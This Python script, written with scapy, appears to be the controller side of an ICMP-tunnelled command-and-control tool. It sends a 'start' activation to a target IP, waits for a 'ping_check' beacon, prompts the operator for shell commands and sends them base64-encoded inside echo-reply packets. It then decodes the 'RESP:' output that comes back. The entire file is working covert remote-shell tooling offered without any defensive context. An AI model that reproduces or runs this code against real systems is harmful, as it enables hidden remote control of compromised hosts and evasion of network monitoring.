from scapy.all import *
import base64
import time

def handle_packet(packet, target_ip):
    if packet.haslayer(ICMP) and packet.haslayer(Raw):
        src_ip = packet[IP].src
        if src_ip != target_ip:
            return  # Ignore packets from other IPs

        raw_bytes = bytes(packet[Raw])
        try:
            payload = raw_bytes.decode(errors='ignore').replace('\x00', '').strip()
        except Exception as e:
            print(f"[!] Failed to decode raw payload: {e}")
            return

        print(f"[DEBUG] Raw payload from {src_ip}: {repr(payload)}")

        if payload == "ping_check":
            cmd = input(f"[{src_ip}]> ")
            encoded_cmd = base64.b64encode(cmd.encode()).decode()
            reply = IP(dst=src_ip)/ICMP(type=0)/Raw(load=encoded_cmd)
            send(reply, verbose=False)

        elif payload.startswith("RESP:"):
            b64_data = payload[5:].strip()
            try:
                decoded = base64.b64decode(b64_data).decode(errors='ignore')
                print(f"\n[+] Response from {src_ip}:\n{decoded}")
            except Exception as e:
                print(f"[!] Failed to decode response: {e}")
                print(f"[!] Raw base64 payload: {b64_data}")

# 🔧 Prompt for target IP before anything else
target_ip = input("Enter target IP to connect to: ").strip()

# 🔑 Send activation signal
send(IP(dst=target_ip)/ICMP(type=0)/Raw(load="start"), verbose=False)
print(f"[+] Sent activation to {target_ip}. Waiting for ping_check...")

# 🎧 Begin sniffing only for that IP
sniff(filter=f"icmp and src host {target_ip}", prn=lambda pkt: handle_packet(pkt, target_ip))
